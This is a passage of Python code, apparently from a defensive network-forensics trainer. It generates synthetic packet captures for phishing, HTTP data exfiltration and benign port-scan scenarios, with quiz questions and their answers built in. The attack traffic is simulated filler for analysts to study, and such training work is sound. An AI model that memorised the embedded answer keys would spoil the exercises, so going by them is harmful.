                   (b"DATA\r\n", b"354 End data with <CR><LF>.<CR><LF>\r\n"), (msg, b"250 2.0.0 Ok: queued as 4F2A11C\r\n"), (b"QUIT\r\n", b"221 2.0.0 Bye\r\n")):
        if cl:
            f.send(cl)
        f.send(sv, False)
    f.close()
    qs = [
        Q("sender", "Who is the email from (envelope MAIL FROM)?", "text", sender, ["Filter: smtp.req.command == \"MAIL\""], flt='smtp.req.command == "MAIL"', field="smtp.req.parameter", verify=None),
        Q("look", f"Look closely at the sender's domain. What's wrong with it?", "choice", "It imitates the company's real domain (look-alike)",
          choices=["It imitates the company's real domain (look-alike)", "Nothing", "It is an internal address"]),
        Q("subject", "What is the subject line?", "text", subj, ["Filter: imf"], flt="imf", field="imf.subject"),
        Q("att", "What is the attachment's file name?", "text", att, ["File → Export Objects → IMF, or expand Internet Message Format."], flt="imf", field="imf.attachment"),
        Q("relay", "Which IP delivered it to the mail gateway?", "ip", relay, flt="smtp.req.command == \"EHLO\"", field="ip.src"),
        Q("to", "Who was it sent to?", "text", rcpt, flt='smtp.req.command == "RCPT"', field="smtp.req.parameter", verify=None),
    ]
    return finish(c, "phish_smtp", "Final notice", "A user forwarded a suspicious email. The gateway's capture shows the delivery - pull out the evidence.",
                  qs, ["smtp", "phishing", "objects"], "Malware", level, {"sender": sender, "att": att})


def sc_exfil_http(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 200, hosts=4)
    victim = users[1]
    dom = "paste-" + rand_label(rng, 5) + ".xyz"
    ip = ext_ip(rng)
    size = rng.randint(180_000, 420_000)
    fname = rng.choice(["customers_full.zip", "db_backup.7z", "contracts.tar"])
    body = (TRAINING_MARK + "\n").encode() * (size // (len(TRAINING_MARK) + 1) + 1)
    body = body[:size]
    t = c.t0 + 80
    f = c.http(t, victim, dom, ip, "POST", f"/upload?name={fname}", 200, body=body, resp_body=b'{"ok":true}', ctype="application/json",
               ua=TOOL_UA["ps"], extra={"Content-Type": "application/octet-stream"})
    qs = [
        Q("victim", "Which host sent the most data OUT of the network?", "ip", victim, ["Statistics → Conversations → IPv4, sort by Bytes A→B."],
          flt=f"ip.dst == {ip} && http.request", field="ip.src"),
        Q("dest", "To which external IP?", "ip", ip, flt=f'http.request.method == "POST" && http.host == "{dom}"', field="ip.dst"),
        Q("method", "Which HTTP method carried the data?", "choice", "POST", choices=["GET", "POST", "PUT", "HEAD"]),
        Q("name", "What file name did it give the upload?", "text", fname, flt='http.request.method == "POST"', field="http.request.uri", verify=None),
        Q("size", "How many bytes were uploaded? (Content-Length)", "int", size, flt=f'http.request.method == "POST" && http.host == "{dom}"', field="http.content_length"),
        Q("ua", "Which program did the upload (User-Agent)?", "choice", "PowerShell", choices=["PowerShell", "Chrome", "Outlook", "Windows Update"]),
        VERDICT("Data exfiltration"),
    ]
    return finish(c, "exfil_http", "Something big left the building", "DLP saw a large upload from the office to an unknown site. Confirm what left and where it went.",
                  qs, ["http", "exfil"], "Exfiltration", level, {"victim": victim, "size": size})


def sc_benign(seed, level=1):
    """A noisy-but-normal capture with an authorised scan from VULN01 during the maintenance window: learn when NOT to escalate."""
    c = Ctx(seed, level)
    rng = c.rng
    noise(c, c.t0, 150, hosts=5)
    scanner = W.SERVERS["VULN01"]["ip"]
    target = W.SERVERS["APP01"]["ip"]
    t = c.t0 + 30
    for p in sorted(rng.sample(range(1, 1025), 40) + [80, 443, 3389]):
        f = c.cap.tcp(scanner, c.eport(scanner), target, p, t)
        if p in (80, 443, 3389):
            f.handshake()
            f.reset(True)
        else:
            f.handshake(refuse=True)
        t += 0.01
    qs = [
        Q("scanner", "Which host is port-scanning APP01?", "ip", scanner, flt=f"ip.dst == {target} && tcp.flags == 0x002 && tcp.dstport < 100", field="ip.src", verify=None),
        Q("who", "Look the scanner up in Assets & Identities (SOC mode). What is it?", "choice", "The authorised vulnerability scanner (VULN01)",
          choices=["The authorised vulnerability scanner (VULN01)", "A hacked workstation", "The domain controller"]),
        VERDICT("Normal traffic - nothing malicious", explain="Same packets as an attack - the difference is context. VULN01 scans on schedule; check the change calendar and document it as benign."),
    ]
    return finish(c, "benign", "Same packets, different story", "An IDS alert says 'port scan against APP01'. Packets don't lie - but context matters.",
                  qs, ["tcp", "triage"], "Reconnaissance", level, {"scanner": scanner})


SCENARIOS = {
    "orientation": (sc_orientation, "Basics", 1), "handshake": (sc_handshake, "Basics", 1), "dns": (sc_dns, "Basics", 1), "http": (sc_http, "Basics", 1),
    "port_scan": (sc_port_scan, "Reconnaissance", 1), "ping_sweep": (sc_ping_sweep, "Reconnaissance", 1), "benign": (sc_benign, "Reconnaissance", 2),
    "ftp_brute": (sc_ftp_brute, "Credential attacks", 1), "ssh_brute": (sc_ssh_brute, "Credential attacks", 2), "http_login": (sc_http_login, "Credential attacks", 1),
    "basic_auth": (sc_basic_auth, "Credential attacks", 1), "telnet": (sc_telnet, "Credential attacks", 1),
    "malware_download": (sc_malware_download, "Malware", 2), "beacon": (sc_beacon, "Malware", 2), "phish_smtp": (sc_phish_smtp, "Malware", 2),
    "dns_tunnel": (sc_dns_tunnel, "Exfiltration", 3), "exfil_http": (sc_exfil_http, "Exfiltration", 2),
    "arp_spoof": (sc_arp_spoof, "Network attacks", 2), "rogue_dhcp": (sc_rogue_dhcp, "Network attacks", 2), "llmnr": (sc_llmnr, "Network attacks", 3),
    "syn_flood": (sc_syn_flood, "Network attacks", 2), "sqli": (sc_sqli, "Web attacks", 2),
}


def build(name, seed, level=1, **kw):
    fn = SCENARIOS[name][0]
    out = fn(seed, level, **kw) if kw else fn(seed, level)
    # fill answers that depend on the finished capture
    for q in out["questions"]:
        if q["answer"] == ["__COUNT__"]:
            q["answer"] = [len(out["frames"])]
        if q["answer"] == ["__STREAM__"]:
            from core.pkt import dissect as D
            port = out.pop("_success_port")
            pk = D.dissect(out["frames"])
            q["answer"] = [next(p.get("tcp.stream") for p in pk if p.get("tcp.srcport") == port and p.get("tcp.dstport") == 22)]
    out.pop("_success_port", None)
    return out
